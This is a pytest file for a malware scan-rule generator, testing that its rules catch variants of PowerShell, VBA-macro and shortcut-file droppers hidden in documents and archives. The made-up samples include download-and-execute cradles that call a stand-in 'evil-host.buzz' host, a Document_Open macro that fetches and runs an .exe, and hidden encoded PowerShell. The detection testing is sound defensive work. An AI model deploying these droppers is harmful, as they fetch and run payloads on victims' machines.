"""Scan rules for scripts and documents: they must find a variant (new address, new payload) and nothing ordinary. All samples are made up."""
import base64, os, struct
import pytest
from docbuild import lnk, ole, ooxml, vba, zipped
from slk import detect, docrules as dr, filetype as ft, pipeline, report, scan
from slk.__main__ import scan_files

PS = '''# {note}
$kestrelFolder = Join-Path $env:APPDATA "{dir}"
function Get-BaronPackage($orchardAddress) {{
    $violinClient = New-Object Net.WebClient
    $violinClient.Headers.Add("X-Falcon-Ticket", "marmalade")
    return $violinClient.DownloadString($orchardAddress)
}}
$baronText = Get-BaronPackage "{url}"
Invoke-Expression $baronText
$blob = "{blob}"
[Reflection.Assembly]::Load([Convert]::FromBase64String($blob)) | Out-Null
Start-Process powershell -WindowStyle Hidden -ArgumentList "-NoProfile -File $kestrelFolder"
'''
ps = lambda n: PS.format(note=f'build {n}', dir=f'dir{n}', url=f'http://host{n}.evil-host.buzz/{n}.txt', blob=base64.b64encode(bytes([n]) * 300).decode())
VBA = '''Sub Document_Open()
  Dim marmaladeShell, orchardPath
  orchardPath = Environ("TEMP") & "\\{n}.exe"
  Call KestrelDownload("http://host{n}.evil-host.buzz/a.exe", orchardPath)
  Set marmaladeShell = CreateObject("WScript.Shell")
  marmaladeShell.Run orchardPath, 0
End Sub
Sub KestrelDownload(baronAddress, baronTarget)
  Set violinRequest = CreateObject("MSXML2.XMLHTTP")
  violinRequest.Open "GET", baronAddress, False: violinRequest.Send
  Set violinStream = CreateObject("ADODB.Stream")
  violinStream.Type = 1: violinStream.Open: violinStream.Write violinRequest.responseBody: violinStream.SaveToFile baronTarget, 2
End Sub
'''

def case(tmp_path, name, raw):
    d = tmp_path / 'in'; d.mkdir(exist_ok=True); (d / name).write_bytes(raw); out = str(tmp_path / 'out'); res = pipeline.run_case(str(d), out); report.write_report(res, out); detect.write(res, out)
    y = tmp_path / 'out/detect/scan.yar'; return scan.load(y.read_text()) if y.exists() else [], out, res


@pytest.mark.parametrize('enc', ['utf-8', 'utf-16'])
def test_script_variant(tmp_path, enc):
    rules, out, res = case(tmp_path, 'a.ps1', ps(1).encode(enc)); assert res['files'][0]['suspicion']['level'] == 'high'
    r, = rules; body = ' '.join(s.body for s in r.strings)
    assert scan.matches(r, ps(2).encode(enc)) and scan.matches(r, ps(2).encode('utf-16le')) and scan.matches(r, ps(2).encode())
    assert 'host1' not in body and 'AQEB' not in body and 'build 1' not in body                     # what changes is not in the rule
    for s in r.strings: at = int(s.note.split()[-1], 16); assert (tmp_path / 'in/a.ps1').read_bytes()[at:].startswith((s.body.encode(), s.body.encode('utf-16le')))

def test_pasted_library_does_not_make_the_rule():
    library = '\n'.join(f'function Kumquat{w}Tangerine($persimmon) {{ return $persimmon.{w}Apricot }}' for w in ('Alpha', 'Bravo', 'Delta', 'Gamma', 'Kappa', 'Lambda', 'Omega', 'Sigma', 'Theta', 'Zeta', 'Iota', 'Rho', 'Tau')) + '\n' + '# filler\n' * 2000
    raw = (library + ps(1)).encode(); at = raw.find(b'DownloadString'); got = dr.made(raw, ft.PS, None, [f'file offset {at:#x}'])
    assert not any('Kumquat' in s.body for s in got[0][2])

@pytest.mark.parametrize('text', ['IEX (New-Object Net.WebClient).DownloadString("http://a.evil-host.buzz/x")', '\n'.join(f'$xqzvbnk{i}wrtp = "{i}"' for i in range(30)), 'echo off\r\nstart notepad.exe\r\n' * 9])
def test_too_little_of_its_own_makes_no_rule(text): assert dr.made(text.encode(), ft.PS, None, []) == []

def test_short_script_says_why(tmp_path):
    rules, out, _ = case(tmp_path, 'a.ps1', b'powershell -w hidden -enc ' + base64.b64encode('IEX (New-Object Net.WebClient).DownloadString("http://a.evil-host.buzz/x")'.encode('utf-16le'))); held = open(os.path.join(out, 'detect/held-back.csv')).read()
    assert not rules and 'too little of its own' in held

def test_shortcut_maker(tmp_path):
    mac = bytes.fromhex('00155d0a1b2c')
    def made(url, mac=mac):
        ids = bytes(16) + bytes(10) + mac; block = struct.pack('<4I', 0x60, 0xA0000003, 0x58, 0) + b'desktop-zq41kestr'[:16].ljust(16, b'\0') + ids * 2
        return lnk('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', f'-w hidden -c iex (New-Object Net.WebClient).DownloadString("{url}")')[:-4] + block + bytes(4)
    rules, _, res = case(tmp_path, 'a.lnk', made('http://a.evil-host.buzz/1')); r, = [r for r in rules if r.name.endswith('maker')]
    assert scan.matches(r, made('http://other.evil-host.buzz/2')) and not scan.matches(r, made('http://a.evil-host.buzz/1', bytes(6)))

def test_macros_inside_documents(tmp_path, capsys):
    proj = '{{{}-1111-4222-8333-444455556666}}'
    def doc(n, pid='0A1B2C3D', new=False):
        files = vba({'ThisDocument': VBA.format(n=n)}, 'VBA_' if new else 'Macros'); files = {**files, ('PROJECT' if new else 'Macros/PROJECT'): f'ID="{proj.format(pid)}"\r\nDocument=ThisDocument\r\n'.encode()}
        return ooxml({'word/vbaProject.bin': ole(files)}) if new else ole({'WordDocument': b'x' * 5000, **files})
    for new, name in ((False, 'a.doc'), (True, 'a.docm')):
        d = tmp_path / name.replace('.', '_'); d.mkdir(); rules, out, res = case(d, name, doc(1, new=new)); assert res['files'][0]['suspicion']['level'] == 'high'
        kinds = {r.name.rsplit('_', 1)[-1]: r for r in rules}; assert {'inside', 'id'} <= set(kinds)
        assert scan.matches(kinds['id'], doc(7)) and not scan.matches(kinds['id'], doc(7, 'FFFFFFF1')) and 'host1' not in scan.dump(kinds['inside'])
        t = d / 'look'; t.mkdir(); (t / 'variant.bin').write_bytes(doc(2, 'FFFFFFF1', new)); (t / 'mail.zip').write_bytes(zipped({'inner/variant.doc': doc(3, 'FFFFFFF1')})); (t / 'fine.txt').write_text('hello')
        capsys.readouterr(); assert scan_files(out, [str(t)]) == 0                                # the packed text is invisible from outside
        assert scan_files(out, [str(t)], True) == 1; said = capsys.readouterr().out; assert said.count('_inside (inside)') == 2 and 'fine.txt' not in said

def test_archive_gets_no_rule_of_its_own(tmp_path):
    rules, out, _ = case(tmp_path, 'a.zip', zipped({'run.ps1': ps(1)})); assert [r.name.rsplit('_', 1)[-1] for r in rules] == ['code'] and scan.matches(rules[0], ps(5).encode())

def test_inside_survives_damage_and_bombs():
    z = zipped({'a.ps1': ps(1), 'b.zip': zipped({'c.ps1': ps(2)})}); assert sum(b'kestrelFolder' in d for d in dr.inside(z, 'z.zip')) >= 2
    for i in range(0, len(z), 7): list(dr.inside(z[:i] + b'\xff\xff' + z[i + 2:], 'z.zip'))
    assert not list(dr.inside(z, 'z.zip', budget=[10]))
